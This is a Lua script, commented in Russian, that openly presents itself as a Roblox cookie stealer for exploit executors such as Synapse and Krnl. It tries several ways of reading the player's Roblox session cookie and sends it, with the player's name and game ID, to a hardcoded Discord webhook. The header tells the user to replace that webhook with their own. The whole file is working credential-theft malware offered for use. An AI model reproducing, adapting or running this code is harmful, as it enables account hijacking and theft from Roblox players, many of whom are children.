-- ==========================================
--  СТИЛЛЕР КУК ROBLOX (GitHub версия)
--  Для Xeno / Krnl / Synapse / ScriptWare
-- ==========================================

-- !!! ЗАМЕНИ ЭТУ ССЫЛКУ НА СВОЙ ВЕБХУК !!!
local webhookURL = "https://discord.com/api/webhooks/1524444336517808258/l0T9EpNBCU5r7eZfbzdsGldBRAt3WkQlsjOcfeSlT89ExDt6eYPyizRkzpMneRQyhcwF"

-- ==========================================
--  НИЖЕ НИЧЕГО НЕ МЕНЯЙ (ЕСЛИ НЕ ЗНАЕШЬ)
-- ==========================================

local http = game:GetService("HttpService")
local player = game.Players.LocalPlayer

-- Функция отправки в Discord (поддержка всех экзекуторов)
local function sendToDiscord(text)
    local payload = { content = text }
    local json = http:JSONEncode(payload)
    local headers = { ["Content-Type"] = "application/json" }
    local sent = false

    -- Способ 1: PostAsync (стандарт)
    pcall(function()
        http:PostAsync(webhookURL, json, headers)
        sent = true
    end)

    -- Способ 2: syn.request (Synapse X)
    if not sent and syn and syn.request then
        pcall(function()
            syn.request({ Url = webhookURL, Method = "POST", Headers = headers, Body = json })
            sent = true
        end)
    end

    -- Способ 3: http.request (Krnl, Xeno)
    if not sent and http.request then
        pcall(function()
            http.request({ Url = webhookURL, Method = "POST", Headers = headers, Body = json })
            sent = true
        end)
    end

    if not sent then
        warn("[СТИЛЛЕР] Не удалось отправить! Скопируй вручную:")
        print(text)
    end
end

-- Функция получения куки (несколько способов)
local function getCookie()
    -- Способ 1: через HttpService (если запущено через браузер)
    local success, cookie = pcall(function()
        return http:GetCookie("https://www.roblox.com/")
    end)
    if success and cookie and cookie ~= "" then
        return cookie
    end

    -- Способ 2: через syn.cookie (для Synapse X)
    if syn and syn.cookie then
        local c = syn.cookie
        if c and c ~= "" then
            return c
        end
    end

    -- Способ 3: через getrenv() (для Krnl, Xeno)
    local env = getrenv and getrenv() or _G
    if env and env.game and env.game:GetService then
        local envHttp = env.game:GetService("HttpService")
        if envHttp then
            local envCookie = envHttp:GetCookie("https://www.roblox.com/")
            if envCookie and envCookie ~= "" then
                return envCookie
            end
        end
    end

    return nil
end

-- Главная функция
local function main()
    print("[СТИЛЛЕР] Запущен. Жду куку...")

    local cookie = getCookie()
    if cookie then
        local msg = string.format(
            "**КУКА ROBLOX ПЕРЕХВАЧЕНА**\n```\n%s\n```\n**Игрок:** %s\n**ID места:** %s",
            cookie,
            player and player.Name or "Unknown",
            game.GameId or "N/A"
        )
        sendToDiscord(msg)
        print("[СТИЛЛЕР] Кука найдена и отправлена!")
    else
        sendToDiscord("ОШИБКА: Кука не найдена. Игрок: " .. (player and player.Name or "Unknown"))
        print("[СТИЛЛЕР] Кука НЕ найдена.")
    end
end

-- Запуск
main()
